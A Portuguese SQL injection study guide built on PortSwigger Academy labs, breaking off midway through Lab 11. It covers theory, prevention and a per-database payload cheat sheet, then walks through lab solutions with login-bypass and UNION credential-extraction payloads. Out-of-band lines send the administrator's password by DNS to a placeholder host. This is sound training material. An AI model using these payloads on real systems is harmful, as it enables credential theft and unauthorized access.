# SQL Injection — Guia Completo PortSwigger

> Documento de referência para pesquisa de segurança. Baseado no conteúdo da PortSwigger Web Security Academy.  
> Cobre teoria, cheat sheet completo e todos os 17 labs oficiais com passos detalhados e payloads exatos.

---

## Sumário

1. [Teoria Completa](#teoria)
2. [Cheat Sheet de Payloads por Banco de Dados](#cheat-sheet)
3. [Labs](#labs)
   - [Lab 1: WHERE clause — hidden data (Apprentice)](#lab-1)
   - [Lab 2: Login bypass (Apprentice)](#lab-2)
   - [Lab 3: UNION — número de colunas (Practitioner)](#lab-3)
   - [Lab 4: UNION — coluna com texto (Practitioner)](#lab-4)
   - [Lab 5: UNION — dados de outras tabelas (Practitioner)](#lab-5)
   - [Lab 6: UNION — múltiplos valores em coluna única (Practitioner)](#lab-6)
   - [Lab 7: Versão do banco Oracle (Practitioner)](#lab-7)
   - [Lab 8: Versão do banco MySQL/Microsoft (Practitioner)](#lab-8)
   - [Lab 9: Listar conteúdo do banco não-Oracle (Practitioner)](#lab-9)
   - [Lab 10: Listar conteúdo do banco Oracle (Practitioner)](#lab-10)
   - [Lab 11: Blind SQLi — respostas condicionais (Practitioner)](#lab-11)
   - [Lab 12: Blind SQLi — erros condicionais (Practitioner)](#lab-12)
   - [Lab 13: Visible error-based SQLi (Practitioner)](#lab-13)
   - [Lab 14: Blind SQLi — time delays (Practitioner)](#lab-14)
   - [Lab 15: Blind SQLi — time delays com extração (Practitioner)](#lab-15)
   - [Lab 16: Blind SQLi — out-of-band (Expert)](#lab-16)
   - [Lab 17: Filter bypass via XML encoding (Practitioner)](#lab-17)

---

## Teoria

### O que é SQL Injection (SQLi)?

SQL Injection é uma vulnerabilidade de segurança web que permite a um atacante interferir nas consultas que uma aplicação faz ao seu banco de dados. Ao inserir ou "injetar" comandos SQL maliciosos nos campos de entrada da aplicação, um atacante pode:

- Ler dados confidenciais do banco que normalmente não estariam acessíveis
- Modificar dados do banco (inserir, atualizar, deletar)
- Executar operações administrativas no banco (como desligar o serviço)
- Recuperar o conteúdo de arquivos do sistema de arquivos do servidor
- Em alguns casos, executar comandos no sistema operacional

### Impacto

Um ataque bem-sucedido pode resultar em:

- Acesso não autorizado a senhas de usuários
- Roubo de dados de cartões de crédito
- Exposição de informações pessoais e corporativas
- Comprometimento persistente da infraestrutura organizacional
- Destruição de dados e negação de serviço

### Como Detectar SQLi

**Testes manuais:**
- Submeter uma aspa simples (`'`) e observar erros ou comportamento anômalo
- Submeter sintaxe SQL específica que avalie para o valor original da entrada e variações que resultem em valores diferentes
- Testar condições booleanas como `OR 1=1` e `OR 1=2` e observar diferenças na resposta
- Injetar payloads que causam atrasos temporais (time delays) quando executados dentro de uma consulta SQL
- Injetar payloads OAST (Out-of-band Application Security Testing) e monitorar interações de rede

**Ferramentas automatizadas:**
- Burp Suite Scanner detecta SQLi automaticamente
- SQLMap para exploração avançada

### Onde SQLi Ocorre

As vulnerabilidades aparecem em diferentes partes das queries SQL:

- Cláusula `WHERE` em declarações `SELECT` (mais comum)
- Valores atualizados em declarações `UPDATE`
- Valores inseridos em declarações `INSERT`
- Nomes de tabelas ou colunas em `SELECT`
- Cláusula `ORDER BY`
- Subconsultas aninhadas

### Tipos de SQL Injection

#### 1. In-Band SQLi (resultado visível na resposta)

**Recuperação de dados ocultos:**

A aplicação constrói uma query como:
```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

Um atacante injeta:
```
https://site.com/products?category=Gifts'--
```

A query resultante ignora a condição `released = 1`:
```sql
SELECT * FROM products WHERE category = 'Gifts'--' AND released = 1
```

Versão mais agressiva que retorna todos os produtos:
```
category=Gifts'+OR+1=1--
```

Query resultante:
```sql
SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1
```

**Subversão da lógica de autenticação:**

Query de login típica:
```sql
SELECT * FROM users WHERE username = 'admin' AND password = 'senha'
```

Injetando no campo username:
```
administrator'--
```

Query resultante (ignora verificação de senha):
```sql
SELECT * FROM users WHERE username = 'administrator'--' AND password = ''
```

#### 2. UNION Attacks (recuperação de dados de outras tabelas)

Quando a resposta da aplicação contém resultados da consulta, o atacante usa `UNION SELECT` para combinar resultados de outras tabelas:

```sql
' UNION SELECT username, password FROM users--
```

**Requisitos para UNION funcionar:**
1. As consultas individuais devem retornar o mesmo número de colunas
2. Os tipos de dados em cada coluna devem ser compatíveis

#### 3. Blind SQL Injection (sem dados visíveis na resposta)

Quando a aplicação não retorna resultados da query diretamente, existem quatro sub-técnicas:

**a) Respostas condicionais:** A aplicação muda o comportamento (ex: exibe ou não uma mensagem) com base no resultado da query.

**b) Erros condicionais:** A aplicação retorna um erro HTTP diferente dependendo se a condição é verdadeira ou falsa.

**c) Time delays:** O atacante injeta funções que pausam a execução e mede o tempo de resposta para inferir verdadeiro/falso.

**d) Out-of-Band (OAST):** O atacante força o servidor a fazer uma requisição DNS ou HTTP para um servidor controlado, exfiltrando dados via subdomínio.

#### 4. SQL Injection de Segunda Ordem

Ocorre quando a aplicação armazena dados do usuário no banco de forma aparentemente segura, mas depois os recupera e os incorpora em uma query SQL sem sanitização adequada. Os dados são "seguros" no momento da inserção mas explorados posteriormente.

#### 5. Error-Based SQL Injection (visível)

Bancos de dados mal configurados retornam mensagens de erro detalhadas que incluem dados da query. Usando funções de conversão de tipo (como `CAST`), é possível forçar o banco a expor dados sensíveis nas mensagens de erro.

### Examinando o Banco de Dados

Após confirmar SQLi, o próximo passo é mapear o banco:

**Identificar o tipo e versão:**

| Banco de Dados | Query |
|---|---|
| Microsoft SQL Server | `SELECT @@version` |
| MySQL | `SELECT @@version` |
| Oracle | `SELECT * FROM v$version` |
| PostgreSQL | `SELECT version()` |

**Listar tabelas (não-Oracle):**
```sql
SELECT table_name FROM information_schema.tables
```

**Listar tabelas (Oracle):**
```sql
SELECT table_name FROM all_tables
```

**Listar colunas de uma tabela (não-Oracle):**
```sql
SELECT column_name FROM information_schema.columns WHERE table_name = 'users'
```

**Listar colunas de uma tabela (Oracle):**
```sql
SELECT column_name FROM all_tab_columns WHERE table_name = 'USERS'
```

### Prevenção

A medida mais efetiva é usar **prepared statements** (consultas parametrizadas):

**Vulnerável (concatenação de string):**
```java
String query = "SELECT * FROM products WHERE category = '"+ input + "'";
Statement statement = connection.createStatement();
ResultSet resultSet = statement.executeQuery(query);
```

**Seguro (parametrizado):**
```java
PreparedStatement statement = connection.prepareStatement(
    "SELECT * FROM products WHERE category = ?"
);
statement.setString(1, input);
ResultSet resultSet = statement.executeQuery();
```

Para partes da query que não podem ser parametrizadas (nomes de tabelas, colunas, ORDER BY), use:
- Listas brancas (allowlist) de valores permitidos
- Lógica diferente que não concatene dados não confiáveis

---

## Cheat Sheet

### Comentários por Banco de Dados

| Banco | Comentário de linha | Comentário de bloco |
|---|---|---|
| Oracle | `--comentario` | `/*comentario*/` |
| Microsoft | `--comentario` | `/*comentario*/` |
| PostgreSQL | `--comentario` | `/*comentario*/` |
| MySQL | `-- comentario` (espaço após --) ou `#comentario` | `/*comentario*/` |

### Concatenação de Strings

| Banco | Sintaxe |
|---|---|
| Oracle | `'foo'\|\|'bar'` |
| Microsoft | `'foo'+'bar'` |
| PostgreSQL | `'foo'\|\|'bar'` |
| MySQL | `'foo' 'bar'` (espaço) ou `CONCAT('foo','bar')` |

### Substring

| Banco | Sintaxe |
|---|---|
| Oracle | `SUBSTR('foobar', 4, 2)` |
| Microsoft | `SUBSTRING('foobar', 4, 2)` |
| PostgreSQL | `SUBSTRING('foobar', 4, 2)` |
| MySQL | `SUBSTRING('foobar', 4, 2)` |

### Versão do Banco

| Banco | Query |
|---|---|
| Oracle | `SELECT banner FROM v$version` ou `SELECT version FROM v$instance` |
| Microsoft | `SELECT @@version` |
| PostgreSQL | `SELECT version()` |
| MySQL | `SELECT @@version` |

### Listagem de Tabelas

| Banco | Query |
|---|---|
| Oracle | `SELECT table_name FROM all_tables` |
| Microsoft | `SELECT table_name FROM information_schema.tables` |
| PostgreSQL | `SELECT table_name FROM information_schema.tables` |
| MySQL | `SELECT table_name FROM information_schema.tables` |

### Listagem de Colunas

| Banco | Query |
|---|---|
| Oracle | `SELECT column_name FROM all_tab_columns WHERE table_name = 'NOME'` |
| Microsoft | `SELECT column_name FROM information_schema.columns WHERE table_name = 'nome'` |
| PostgreSQL | `SELECT column_name FROM information_schema.columns WHERE table_name = 'nome'` |
| MySQL | `SELECT column_name FROM information_schema.columns WHERE table_name = 'nome'` |

### Erros Condicionais (Conditional Errors)

| Banco | Payload |
|---|---|
| Oracle | `SELECT CASE WHEN (CONDICAO) THEN TO_CHAR(1/0) ELSE NULL END FROM dual` |
| Microsoft | `SELECT CASE WHEN (CONDICAO) THEN 1/0 ELSE NULL END` |
| PostgreSQL | `1 = (SELECT CASE WHEN (CONDICAO) THEN 1/(SELECT 0) ELSE NULL END)` |
| MySQL | `SELECT IF(CONDICAO, (SELECT table_name FROM information_schema.tables), 'a')` |

### Extração via Mensagens de Erro

| Banco | Payload |
|---|---|
| Microsoft | `SELECT CAST((SELECT senha FROM users LIMIT 1) AS int)` |
| PostgreSQL | `SELECT CAST((SELECT senha FROM users LIMIT 1) AS int)` |
| MySQL | `SELECT EXTRACTVALUE(1, CONCAT(0x5c, (SELECT 'segredo')))` |

### Time Delays

| Banco | Delay incondicional | Delay condicional |
|---|---|---|
| Oracle | `dbms_pipe.receive_message(('a'),10)` | `SELECT CASE WHEN (CONDICAO) THEN 'a'\|\|dbms_pipe.receive_message(('a'),10) ELSE NULL END FROM dual` |
| Microsoft | `WAITFOR DELAY '0:0:10'` | `IF (CONDICAO) WAITFOR DELAY '0:0:10'` |
| PostgreSQL | `SELECT pg_sleep(10)` | `SELECT CASE WHEN (CONDICAO) THEN pg_sleep(10) ELSE pg_sleep(0) END` |
| MySQL | `SELECT SLEEP(10)` | `SELECT IF(CONDICAO, SLEEP(10), 'a')` |

### DNS Lookup / Out-of-Band (OAST)

**Oracle (via XXE):**
```sql
SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://COLABORADOR/"> %remote;]>'),'/l') FROM dual
```

**Oracle (privilégios elevados):**
```sql
SELECT UTL_INADDR.get_host_address('COLABORADOR')
```

**Microsoft SQL Server:**
```sql
exec master..xp_dirtree '//COLABORADOR/a'
```

**PostgreSQL:**
```sql
copy (SELECT '') to program 'nslookup COLABORADOR'
```

**MySQL (somente Windows):**
```sql
LOAD_FILE('\\\\COLABORADOR\\a')
```

### DNS com Exfiltração de Dados

**Oracle:**
```sql
SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT senha FROM users WHERE username='administrator')||'.COLABORADOR/"> %remote;]>'),'/l') FROM dual
```

**Microsoft SQL Server:**
```sql
declare @p varchar(1024);
set @p=(SELECT senha FROM users WHERE username='administrator');
exec('master..xp_dirtree "//'+@p+'.COLABORADOR/a"')
```

### Batch Queries (múltiplas queries na mesma requisição)

| Banco | Suporte | Sintaxe |
|---|---|---|
| Oracle | Nao suporta | — |
| Microsoft | Sim | `query1; query2` |
| PostgreSQL | Sim | `query1; query2` |
| MySQL | Limitado | `query1; query2` (depende da API) |

---

## Labs

---

### Lab 1: SQL injection vulnerability in WHERE clause allowing retrieval of hidden data — Apprentice {#lab-1}

**URL do lab:** https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data

**Objetivo:** Explorar uma vulnerabilidade de SQL injection no filtro de categoria de produtos para exibir todos os produtos, incluindo os não lançados.

**Contexto:**

A aplicação constrói a seguinte query SQL quando o usuário filtra por categoria:

```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

A condição `released = 1` oculta produtos que ainda não foram lançados. O parâmetro `category` na URL é vulnerável a injeção.

**Passos:**

1. Abra o laboratório e observe os produtos listados em qualquer categoria (ex: "Gifts").
2. Observe a URL: `https://lab-id.web-security-academy.net/filter?category=Gifts`
3. Modifique o valor do parâmetro `category` diretamente na URL ou via Burp Suite Repeater.
4. Injete o payload abaixo no parâmetro `category`.
5. Envie a requisição e observe que todos os produtos (incluindo os não lançados) aparecem na resposta.

**Payload:**

```
' OR 1=1--
```

**URL completa com o payload:**

```
https://lab-id.web-security-academy.net/filter?category=Gifts'+OR+1=1--
```

**Query SQL resultante:**

```sql
SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1
```

**Explicação:**

- A aspa simples (`'`) fecha a string da categoria no SQL.
- `OR 1=1` adiciona uma condição que é sempre verdadeira, fazendo a cláusula WHERE retornar todos os registros.
- O duplo traço (`--`) comenta o restante da query original, eliminando a condição `AND released = 1`.
- O resultado: todos os produtos são retornados, independente do status `released`.

---

### Lab 2: SQL injection vulnerability allowing login bypass — Apprentice {#lab-2}

**URL do lab:** https://portswigger.net/web-security/sql-injection/lab-login-bypass

**Objetivo:** Explorar uma vulnerabilidade de SQL injection no formulário de login para autenticar como o usuário `administrator` sem conhecer a senha.

**Contexto:**

A aplicação executa a seguinte query SQL no login:

```sql
SELECT * FROM users WHERE username = 'admin' AND password = 'senha_aqui'
```

O campo `username` é vulnerável à injeção.

**Passos:**

1. Acesse a página de login da aplicação (`/login`).
2. No campo **username**, insira o payload abaixo.
3. No campo **password**, insira qualquer valor (pode ser deixado em branco ou com texto qualquer).
4. Clique em "Log in".
5. A aplicação redirecionará para a área autenticada como `administrator`.

**Payload (campo username):**

```sql
administrator'--
```

**Query SQL resultante:**

```sql
SELECT * FROM users WHERE username = 'administrator'--' AND password = ''
```

**Explicação:**

- Ao inserir `administrator'--` no campo username, a query é modificada.
- A aspa simples fecha a string do username.
- O duplo traço (`--`) comenta todo o restante da query, incluindo `AND password = '...'`.
- O banco de dados autentica o usuário `administrator` sem verificar a senha.
- A resposta será um redirecionamento HTTP 302, indicando login bem-sucedido.

**Variação alternativa (campo password):**

```sql
' OR 1=1--
```

Com `administrator` no campo username e esse payload no campo password, a query resultante também autentica.

---

### Lab 3: SQL injection UNION attack, determining the number of columns returned by the query — Practitioner {#lab-3}

**URL do lab:** https://portswigger.net/web-security/sql-injection/union-attacks/lab-determine-number-of-columns

**Objetivo:** Determinar o número de colunas retornadas pela query através de um UNION attack, fazendo a aplicação retornar uma linha adicional contendo valores NULL.

**Contexto:**

A aplicação executa uma query com o parâmetro `category`. Para um UNION attack funcionar, a query injetada deve retornar o mesmo número de colunas que a query original. O objetivo é descobrir esse número.

**Técnica 1 — ORDER BY incremental:**

Injete cláusulas ORDER BY incrementando o índice até obter erro:

```sql
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
' ORDER BY 4--   ← erro ocorre aqui (se a query tiver 3 colunas)
```

Quando o índice excede o número real de colunas, o banco retorna um erro como:
`"The ORDER BY position number 4 is out of range of the number of items in the select list."`

Portanto: se ORDER BY 3 funciona mas ORDER BY 4 dá erro, existem **3 colunas**.

**Técnica 2 — UNION SELECT NULL (método preferido neste lab):**

Adicione NULLs incrementalmente até a query ter sucesso (HTTP 200 em vez de erro):

```sql
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--   ← sucesso (200 OK)
```

O NULL é usado porque é compatível com qualquer tipo de dado, maximizando a chance de sucesso independente dos tipos de colunas.

**Passos:**

1. Intercepte no Burp Suite a requisição `GET /filter?category=Gifts`.
2. Envie para o Repeater.
3. Modifique o parâmetro `category` com cada payload abaixo, incrementando os NULLs:

**Payload progressivo:**

```
Gifts'+UNION+SELECT+NULL--
Gifts'+UNION+SELECT+NULL,NULL--
Gifts'+UNION+SELECT+NULL,NULL,NULL--
```

4. Observe a resposta: quando a quantidade de NULLs corresponde ao número de colunas, a resposta será HTTP 200 com uma linha extra na tabela (com valores vazios/nulos).
5. O lab é resolvido quando a requisição com o número correto de NULLs for enviada com sucesso.

**Nota sobre Oracle:**

Em bancos Oracle, todo SELECT precisa de uma cláusula FROM. Use a tabela `dual`:

```sql
' UNION SELECT NULL FROM dual--
' UNION SELECT NULL,NULL FROM dual--
```

**Explicação:**

- O UNION permite combinar resultados de duas queries SELECT.
- Ao adicionar NULL por NULL, estamos testando cada contagem possível de colunas.
- Quando o número de NULLs corresponde ao número de colunas da query original, o banco aceita a query e retorna a linha extra com valores nulos.
- Isso estabelece a base para todos os ataques UNION subsequentes.

---

### Lab 4: SQL injection UNION attack, finding a column containing text — Practitioner {#lab-4}

**URL do lab:** https://portswigger.net/web-security/sql-injection/union-attacks/lab-find-column-containing-text

**Objetivo:** Descobrir qual coluna retornada pela query contém dados de texto (string), substituindo cada NULL por um valor de texto e observando qual não gera erro.

**Contexto:**

Após determinar o número de colunas (neste lab são 3), o próximo passo é identificar quais colunas aceitam dados de texto. O lab fornece um valor aleatório específico (ex: `'WmCXJG'`) que você deve fazer aparecer na resposta.

**Passos:**

1. Primeiro, confirme o número de colunas (use a técnica do Lab 3 — são 3 colunas).
2. O lab exibe na página uma string aleatória que você deve injetar (ex: `'WmCXJG'`).
3. Substitua cada NULL por uma string `'a'` para descobrir qual coluna aceita texto:

**Payloads para testar cada coluna:**

```sql
' UNION SELECT 'a',NULL,NULL--
```
```sql
' UNION SELECT NULL,'a',NULL--
```
```sql
' UNION SELECT NULL,NULL,'a'--
```

4. Quando a string `'a'` aparecer na resposta da aplicação, você encontrou a coluna compatível com texto.
5. Substitua `'a'` pelo valor exato fornecido pelo lab:

**Payload final (exemplo com valor na 2ª coluna):**

```sql
' UNION SELECT NULL,'WmCXJG',NULL--
```

**URL com payload:**

```
/filter?category=Gifts'+UNION+SELECT+NULL,'WmCXJG',NULL--
```

**Explicação:**

- Nem todas as colunas de uma query aceitam dados de texto. Algumas podem conter inteiros ou outros tipos.
- Se uma coluna espera um inteiro e você injeta uma string, o banco retorna um erro de conversão de tipo como: `"Conversion failed when converting the varchar value 'a' to data type int."`
- Testando cada posição sistematicamente, identificamos qual coluna é do tipo string.
- Isso é fundamental para ataques subsequentes onde precisamos extrair dados textuais (como senhas).

---

### Lab 5: SQL injection UNION attack, retrieving data from other tables — Practitioner {#lab-5}

**URL do lab:** https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-data-from-other-tables

**Objetivo:** Usar um UNION attack para recuperar todos os usernames e senhas da tabela `users`, depois fazer login como `administrator`.

**Contexto:**

O banco de dados contém uma tabela chamada `users` com colunas `username` e `password`. A query original retorna 2 colunas, ambas compatíveis com texto (string).

**Passos:**

1. Confirme o número de colunas (são 2):

```sql
' UNION SELECT NULL,NULL--
```

2. Confirme que ambas as colunas aceitam texto:

```sql
' UNION SELECT 'abc','def'--
```

Se a resposta contiver `abc` e `def`, ambas são colunas de texto.

3. Execute o UNION para recuperar as credenciais:

**Payload principal:**

```sql
' UNION SELECT username,password FROM users--
```

**URL completa:**

```
/filter?category=Gifts'+UNION+SELECT+username,password+FROM+users--
```

4. A resposta da aplicação exibirá os usernames e senhas da tabela `users`.
5. Localize a linha com `administrator` e copie a senha.
6. Acesse `/login` e faça login com `administrator` e a senha obtida.

**Explicação:**

- Este é o ataque UNION clássico para exfiltração de credenciais.
- Como a query original retorna 2 colunas de texto, o UNION com `username, password FROM users` é direto — os tipos de dados são compatíveis.
- Em cenários reais, o nome das tabelas e colunas deve ser descoberto primeiro via `information_schema` (labs 9 e 10).
- O lab assume que você já conhece os nomes `users`, `username` e `password` para simplificar o exercício.

---

### Lab 6: SQL injection UNION attack, retrieving multiple values in a single column — Practitioner {#lab-6}

**URL do lab:** https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-multiple-values-in-single-column

**Objetivo:** Usar um UNION attack para recuperar usernames e senhas da tabela `users`, concatenando ambos em uma única coluna de texto, e depois fazer login como `administrator`.

**Contexto:**

A query retorna 2 colunas, mas apenas a **segunda** é compatível com string. A primeira coluna é numérica (inteiro). Isso impede usar o UNION simples com `username, password` diretamente. A solução é concatenar os dois valores em um único campo de texto.

**Passos:**

1. Confirme o número de colunas (são 2):

```sql
' UNION SELECT NULL,NULL--
```

2. Teste qual coluna aceita texto:

```sql
' UNION SELECT 'a',NULL--    ← deve gerar erro (1ª coluna é int)
' UNION SELECT NULL,'a'--    ← deve funcionar (2ª coluna é string)
```

3. Para extrair username e senha juntos na coluna 2, use concatenação. O banco usado neste lab é **PostgreSQL**:

**Payload com concatenação (PostgreSQL/Oracle):**

```sql
' UNION SELECT NULL,username||'~'||password FROM users--
```

**URL com payload:**

```
/filter?category=Gifts'+UNION+SELECT+NULL,username||'~'||password+FROM+users--
```

4. A resposta exibirá as credenciais no formato `administrator~senhaaqui`, `wiener~peter`, `carlos~montoya`.
5. Localize `administrator~...` e extraia a senha.
6. Faça login como `administrator`.

**Separadores alternativos:**

```sql
username||'<-->'||password
username||':'||password
username||chr(58)||password   -- usando código ASCII para ':'
```

**Concatenação por banco de dados:**

| Banco | Payload |
|---|---|
| Oracle/PostgreSQL | `username\|\|'~'\|\|password` |
| Microsoft | `username+'~'+password` |
| MySQL | `CONCAT(username,'~',password)` |

**Explicação:**

- Quando apenas uma coluna de texto está disponível mas precisamos de dois campos, a concatenação é a solução.
- O separador `~` (til) garante que possamos distinguir username de password na string resultante.
- Esse cenário é muito comum em ambientes reais onde o schema da aplicação não expõe múltiplas colunas de texto.

---

### Lab 7: SQL injection attack, querying the database type and version on Oracle — Practitioner {#lab-7}

**URL do lab:** https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-oracle

**Objetivo:** Exibir a string de versão do banco de dados Oracle usando um UNION attack.

**Contexto:**

O banco de dados é Oracle. Em Oracle, todo `SELECT` deve incluir uma cláusula `FROM`. A tabela built-in `dual` é usada quando não se precisa de dados reais. A view `v$version` contém informações de versão do banco.

**Passos:**

1. Confirme o número de colunas usando a tabela `dual` do Oracle:

```sql
' UNION SELECT NULL,NULL FROM dual--
```

2. Confirme quais colunas aceitam texto:

```sql
' UNION SELECT 'a','a' FROM dual--
```

3. Execute a query de versão. Para Oracle, use `v$version`:

**Payload principal:**

```sql
' UNION SELECT banner,NULL FROM v$version--
```

**Alternativa (retorna apenas o número de versão):**

```sql
' UNION SELECT version,NULL FROM v$instance--
```

**URL com payload:**

```
/filter?category=Gifts'+UNION+SELECT+banner,NULL+FROM+v$version--
```

4. A resposta exibirá a string de versão completa, algo como:
   `Oracle Database 11g Express Edition Release 11.2.0.2.0 - 64bit Production`

**Explicação:**

- A view `v$version` no Oracle contém múltiplas linhas com informações do banco e dos componentes.
- A coluna `banner` contém a descrição completa de cada componente.
- A particularidade do Oracle de exigir `FROM` torna o uso de `FROM dual` obrigatório em queries sem tabela real.
- Identificar o tipo de banco é o primeiro passo em qualquer engajamento real, pois determina quais payloads funcionarão.

---

### Lab 8: SQL injection attack, querying the database type and version on MySQL and Microsoft — Practitioner {#lab-8}

**URL do lab:** https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-mysql-microsoft

**Objetivo:** Exibir a string de versão do banco de dados MySQL (ou Microsoft SQL Server) usando um UNION attack.

**Contexto:**

O banco é MySQL. No MySQL, o caractere de comentário `--` deve ser seguido de um espaço (`-- `), mas em URLs isso pode causar problemas. O caractere `#` funciona como comentário de linha no MySQL e é mais confiável em alguns contextos.

**Passos:**

1. Confirme o número de colunas (são 2):

```sql
' UNION SELECT NULL,NULL-- -
```

Ou usando `#` como comentário no MySQL:

```sql
' UNION SELECT NULL,NULL#
```

2. Confirme que ambas as colunas aceitam texto:

```sql
' UNION SELECT 'a','b'#
```

3. Execute a query de versão. Para MySQL e Microsoft, use `@@version`:

**Payload principal:**

```sql
' UNION SELECT @@version,NULL#
```

**Alternativa (colocando versão na 2ª coluna):**

```sql
' UNION SELECT 'a',@@version#
```

**URL com payload:**

```
/filter?category=Gifts'+UNION+SELECT+'a',@@version#
```

4. A resposta exibirá a string de versão do MySQL, algo como:
   `8.0.32-0ubuntu0.20.04.2`

**Diferença entre MySQL e Microsoft SQL Server:**

| Banco | Query de versão | Comentário preferido |
|---|---|---|
| MySQL | `SELECT @@version` | `#` ou `-- ` |
| Microsoft SQL Server | `SELECT @@version` | `--` ou `/* */` |

**Explicação:**

- `@@version` é uma variável de sistema disponível tanto no MySQL quanto no Microsoft SQL Server.
- O `#` como comentário é exclusivo do MySQL — no Microsoft usa-se `--`.
- A diferença nos comentários é crucial: um payload que funciona no MySQL pode falhar no Microsoft SQL Server e vice-versa.
- Identificar o banco antes de explorar evita payloads incorretos.

---

### Lab 9: SQL injection attack, listing the database contents on non-Oracle databases — Practitioner {#lab-9}

**URL do lab:** https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle

**Objetivo:** Listar o conteúdo do banco de dados para encontrar a tabela de usuários, descobrir as colunas de credenciais e fazer login como `administrator`.

**Contexto:**

O banco é PostgreSQL ou MySQL (não Oracle). O schema `information_schema` contém metadados sobre todas as tabelas e colunas. A tabela de usuários tem um nome aleatório como `users_abcdef`.

**Passos detalhados:**

**Etapa 1 — Determinar número de colunas:**

```sql
' UNION SELECT NULL,NULL--
```

São 2 colunas, ambas de texto.

**Etapa 2 — Listar todas as tabelas do banco:**

```sql
' UNION SELECT table_name,NULL FROM information_schema.tables--
```

**URL:**
```
/filter?category=Gifts'+UNION+SELECT+table_name,NULL+FROM+information_schema.tables--
```

A resposta exibirá centenas de tabelas. Procure uma com nome parecido com `users_xxxx`.

**Etapa 3 — Listar colunas da tabela de usuários:**

Substituindo `'users_abcdef'` pelo nome real encontrado:

```sql
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users_abcdef'--
```

**URL:**
```
/filter?category=Gifts'+UNION+SELECT+column_name,NULL+FROM+information_schema.columns+WHERE+table_name='users_abcdef'--
```

A resposta exibirá as colunas, como `username_xxx` e `password_xxx`.

**Etapa 4 — Extrair credenciais:**

Substituindo pelos nomes reais de tabela e colunas:

```sql
' UNION SELECT username_xxx,password_xxx FROM users_abcdef--
```

**Etapa 5 — Fazer login:**

Use as credenciais do `administrator` para fazer login em `/login`.

**Dica de filtragem:**

Para reduzir o ruído na listagem de tabelas, filtre por tabelas que não sejam do sistema:

```sql
' UNION SELECT table_name,NULL FROM information_schema.tables WHERE table_schema='public'--
```

**Explicação:**

- `information_schema` é um schema de metadados padrão em MySQL, PostgreSQL e Microsoft SQL Server.
- `information_schema.tables` lista todas as tabelas do banco com suas propriedades.
- `information_schema.columns` lista todas as colunas de todas as tabelas.
- O nome aleatório da tabela é uma medida de ofuscação que não impede a enumeração, apenas exige o passo adicional de descoberta.

---

### Lab 10: SQL injection attack, listing the database contents on Oracle — Practitioner {#lab-10}

**URL do lab:** https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-oracle

**Objetivo:** Listar o conteúdo do banco Oracle para encontrar a tabela de usuários com nome aleatório, descobrir as colunas e fazer login como `administrator`.

**Contexto:**

O banco é Oracle. Em vez de `information_schema`, o Oracle usa `all_tables` e `all_tab_columns`. Em Oracle, todo SELECT precisa de `FROM`.

**Passos detalhados:**

**Etapa 1 — Confirmar número de colunas com Oracle syntax:**

```sql
' UNION SELECT NULL,NULL FROM dual--
```

São 2 colunas de texto.

**Etapa 2 — Listar todas as tabelas do Oracle:**

```sql
' UNION SELECT table_name,NULL FROM all_tables--
```

**URL:**
```
/filter?category=Gifts'+UNION+SELECT+table_name,NULL+FROM+all_tables--
```

Procure uma tabela com nome parecido com `USERS_ABCDEF` (Oracle usa maiúsculas).

**Etapa 3 — Listar colunas da tabela encontrada:**

```sql
' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='USERS_ABCDEF'--
```

**URL:**
```
/filter?category=Gifts'+UNION+SELECT+column_name,NULL+FROM+all_tab_columns+WHERE+table_name='USERS_ABCDEF'--
```

**Etapa 4 — Extrair credenciais:**

```sql
' UNION SELECT USERNAME_XXX,PASSWORD_XXX FROM USERS_ABCDEF--
```

**Etapa 5 — Fazer login:**

Use as credenciais do `administrator` em `/login`.

**Comparação Oracle vs non-Oracle:**

| Ação | non-Oracle | Oracle |
|---|---|---|
| Listar tabelas | `information_schema.tables` | `all_tables` |
| Listar colunas | `information_schema.columns` | `all_tab_columns` |
| FROM em SELECT simples | Não necessário | Obrigatório (use `dual`) |
| Case sensitivity | Minúsculas | MAIÚSCULAS |

**Explicação:**

- Oracle não implementa o `information_schema` padrão SQL.
- `all_tables` retorna todas as tabelas acessíveis ao usuário atual no Oracle.
- `all_tab_columns` é equivalente ao `information_schema.columns` para Oracle.
- A diferença de case (maiúsculas no Oracle) pode causar falhas se o nome da tabela for passado em minúsculas.

---

### Lab 11: Blind SQL injection with conditional responses — Practitioner {#lab-11}

**URL do lab:** https://portswigger.net/web-security/sql-injection/blind/lab-conditional-responses

**Objetivo:** Explorar uma vulnerabilidade de blind SQL injection no cookie `TrackingId` para descobrir a senha do usuário `administrator` e fazer login, usando como oráculo o texto "Welcome back" que aparece quando a query retorna resultados.

**Contexto:**

- A aplicação executa: `SELECT TrackingId FROM TrackedUsers WHERE TrackingId = '<cookie_value>'`
- Se a query retornar resultados, exibe "Welcome back" na página
- Se não retornar, a mensagem não aparece
- Usando essa diferença de resposta, podemos inferir verdadeiro/falso sobre dados do banco

**Etapa 1 — Confirmar a vulnerabilidade:**

```
TrackingId=xyz' AND '1'='1
```
→ "Welcome back" aparece (condição verdadeira)

```
TrackingId=xyz' AND '1'='2
```
→ "Welcome back" NÃO aparece (condição falsa)

**Etapa 2 — Confirmar que a tabela `users` existe:**

```
TrackingId=xyz' AND (SELECT 'a' FROM users LIMIT 1)='a
```
→ Se "Welcome back" aparecer, a tabela `users` existe.

**Etapa 3 — Confirmar que o usuário `administrator` existe:**

```
TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator')='a
```
